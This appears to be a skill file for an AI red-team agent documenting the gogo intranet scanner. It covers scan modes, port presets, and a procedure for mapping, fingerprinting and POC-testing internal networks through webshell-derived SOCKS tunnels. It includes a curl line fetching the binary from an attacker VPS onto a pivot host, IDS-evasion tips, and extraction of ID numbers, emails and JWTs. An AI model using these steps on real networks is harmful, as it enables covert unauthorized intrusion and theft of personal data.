---
name: gogo-intranet
description: gogo v2.15.0 high-performance intranet scanning engine: smart/supersmart modes, active + passive fingerprinting, key information extraction (title/cert/JWT/email/ID card), nuclei template POCs, controllable packet rate and low noise
whenToUse: After entering an intranet, to quickly map large segments (/16 /12), to get fingerprints and key information, and to send as few packets as possible without being noticed
role: internal
enabled: true
---

# gogo (intranet mapping and fingerprinting engine)

`gogo` = **a highly concurrent, low-noise, highly configurable mapping engine**. By Chain Reactors, designed specifically for red-team intranet scenarios:
minimum-packet principle, active + passive fingerprinting, key information extraction, a kernel-level POC engine (neutron, compatible with nuclei templates),
and support for custom DSL/workflow. **Lay out the surface with gogo first, then hit targets with fscan.**

## Division of labor with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strength | Large-segment mapping, fingerprints, information extraction, controllable packet rate | Weak-credential brute-force, unauthorized access, high-risk vulnerabilities, exploitation |
| Default noise | Low (`--opsec`, adjustable threads/timeouts) | High (600 threads + brute-force + POC all on) |
| Output | `.dat` (deflate JSON Lines) + formatted | txt/json/csv |
| Typical usage | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binary

```
Local : $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, ships 3138 fingerprints)
        $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
        $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS   : http://<你的VPS_IP>:9100/gogo                          (the payload directory of skill vps-reverse-shell)
Docs  : https://chainreactors.github.io/wiki/gogo/
Tpls  : https://github.com/chainreactors/templates

# Jump onto the pivot host/target and run it
curl -o gogo http://<你的VPS_IP>:9100/gogo && chmod +x gogo
```

The install script does not download gogo; you must place it at the main file path yourself. The Windows and ARM files likewise must be supplied by you; on the current platform only the main file above is used.

> **Placeholder convention**: `<你的VPS_IP>` = `<YOUR_VPS_IP>`, `<模板名>` = `<template name>`. These are literal placeholders left in Chinese on purpose — substitute real values.

**Zero dependencies**: a single static binary with all fingerprints and extraction rules built in; it even runs on Windows 2003. **No** extra configuration files are needed.

## Discipline

1. **Scope**: use `--exclude` / `--exclude-file` to exclude segments outside the authorized range; do not scan the office network or cloud metadata ranges.
2. **Reconnoiter before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` — the intranet topology often saves half the scanning.
3. **OPSEC**: add `--opsec` in sensitive environments, push threads down to `-t 200~500`, timeout `-d 3`; on large segments you must filter with `--ping` first.
4. **Do not use `-p -` (all ports) on large segments** — that is suicidal packet flooding; do `top2` first, then all ports on live hosts.

## Core concepts

### Port presets (the soul of this tool)

```bash
gogo -P port        # list every preset tag and its corresponding ports
```

Common tags: `top1`(80,443,8080) · `top2`(hundreds of common web/service ports) · `top3` · `common`(common in intranets) ·
`win`(135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all`(the full set)

```bash
p combinations: -p top2,win,db          # any comma-separated combination
p ranges: -p 1-1000                     # an interval
p everything: -p -                      # equals 1-65535 (use with care)
p single points: -p 6379,mysql,12345
```

### Three scanning modes

| Mode | Parameter | Applicable to |
| --- | --- | --- |
| default | (default) | Single IP / small segment (within /24) |
| smart | `-m s` | /24~/16, AB-segment probing + heuristic expansion |
| supersmart | `-m ss` | Large intranets of /16 or larger; probe points first, then filter segments |
| sc | `-m sc` | Known target segment needing finer port coverage |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### workflow (save complex commands as presets)

```bash
gogo -P workflow     # list every workflow
gogo -w 10           # equivalent to running the 10.0.0.0/8 supersmart full flow (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # common intranet C-segments (the 10/172/192 three)
gogo -w 10 -i 11.0.0.0/8 -p top2   # command-line parameters override the workflow's
```

## Parameter quick reference (measured against v2.15.0 `-h`)

> **Multi-character long parameters must use a double dash**: `--ipp`, `--sp`, `--ef`, `--af`. A single dash is only for single characters such as `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   targets, comma-separated for several
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> target list file        -L  read targets from stdin
-j <file> reuse previous results (.dat) or an ip:port list to keep digging     -J  read from stdin
```

**Output**
```
-f <file>        output filename         --path  output directory
-o <fmt>         command-line output format     -O <fmt>  file output format (jsonlines by default)
--af             automatically name the output file (.dat, deflate JSON Lines)
--hf             automatically name hidden files   -C  disable compression      --tee  also keep console output
-q/--quiet       drop logs and keep only results (always add this when chaining tools)
-F <file>        format an existing .dat result
--filter / --output-filter / --scan-filter   historical filter / live filter / early stop
```

**Smart scanning**
```
-m/--mod  default|s|ss|sc    scan mode
--ping                       ICMP filtering first (mandatory on large segments)
-n/--no                      do smart scanning only, without entering the default scan
--sp   smart port probe (80 by default; icmp by default in ss mode)
--ipp  AB-segment IP probe (1,254 by default)
```

**Performance and stealth**
```
-t/--thread <n>     concurrency (linux default 4000; 200~1000 recommended on intranets)
-d/--timeout <s>   timeout (default 2)
-D/--ssl-timeout     SSL timeout
--opsec             low-noise mode (enable in sensitive environments)
-s/--spray          port-priority spraying (enabled automatically when ports >500)
--no-spray          force spraying off
```

**Fingerprints and extraction**
```
-v/--verbose         active fingerprinting (without this there are only passive fingerprints; less information but quieter)
--ff <file>          custom fingerprint library
--extract "<regex>"  custom extraction regex
gogo -P extract      view the built-in extraction rules (jwt / mail / idcard / phone / ip etc.)
```

**Vulnerabilities (neutron kernel)**
```
-e/--exploit         enable POC scanning (use together with -v as -ev)
-E <name>            specify a template name        --ef <file>  specify a template file
--payload <s>        specify the payload      --attack-type sniper|clusterbomb|pitchfork
```

**Proxies**
```
--proxy socks5://127.0.0.1:11111      # verified working; goes through the suo5 / ssh -D tunnel
```

## Standard operating procedure (SOP)

```bash
# 0) Reconnoiter
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) Large-segment mapping (quiet, probe liveness first, results to a file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) Review the results (human-like)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) All ports + active fingerprinting on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) Targeted POC runs (only against targets with confirmed fingerprints)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <模板名>   # <模板名> = <template name>

# 5) Reuse the previous step's results to keep digging (no re-scan)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping through a tunnel (the main intranet penetration path)

```bash
# Prerequisite: skill suo5-tunnel has established a socks5, or ssh -D in vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# Empirically: gogo --proxy socks5:// really pushes traffic into the tunnel (scanning through the VPS yields the VPS's SSH fingerprint)
```

In tunnel scenarios lower `-t` to within 300 and raise `-d` to 5, otherwise the tunnel will drop packets and cause misjudgments.

## Persisting results (mandatory)

gogo's `.dat` is compressed JSON Lines; format it first and then parse it into the database:

```bash
./gogo -F ./result.dat -o json -f result.json      # convert to JSON (measured output structure below)
python3 tools/parse.py result.json
# Parsing notes: the top level is {config, ip, data:[...]}; each entry has ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# Measured single entry: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# Persistence discipline (same as fscan)
redteam_asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
redteam_web_list       # afterwards the web-fingerprint skill fills in URL/title
redteam_vuln_add       { engagement, target, name, severity, evidence_ref }   # 必须配证据（must be paired with evidence）
```

**Note**: gogo's framework/fingerprint results go into the asset's `fingerprint` field; do not leave them only in the terminal.
Extracted sensitive information found by scanning (emails/ID cards/JWT) belongs to the "large amounts of sensitive information" scoring item — record it with `redteam_vuln_add` +
`redteam_score_hit`, with evidence in `runs/`.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Parameter errors | Use a double dash for long parameters (`--af`, not `-af`); `-P` only accepts `port/workflow/neutron/extract` |
| Result file not found | `--af` writes into the **same directory as the binary**; add `--path` to specify a directory |
| Almost no results on a large segment | `--ping` misses hosts that block ping; drop `--ping` or adjust the probe with `--ipp` |
| Scanning too slow | Raise `-t`, lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` on large segments |
| Detected by IDS | `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; do not use `-p -` |
| Lots of timeouts through a tunnel | Lower `-t`, raise `-d`; tunnel bandwidth is the bottleneck |
| Want results without logs | `-q` (always add it when chaining tools) |

## Related skills

- `fscan-intranet`: brute-force and exploitation after the surface is laid out
- `suo5-tunnel`: WebShell → SOCKS5, giving gogo its `--proxy` entry point
- `vps-reverse-shell`: tunnels and payload delivery
- `web-fingerprint` / `asset-correlation`: further correlate gogo's results into an asset graph
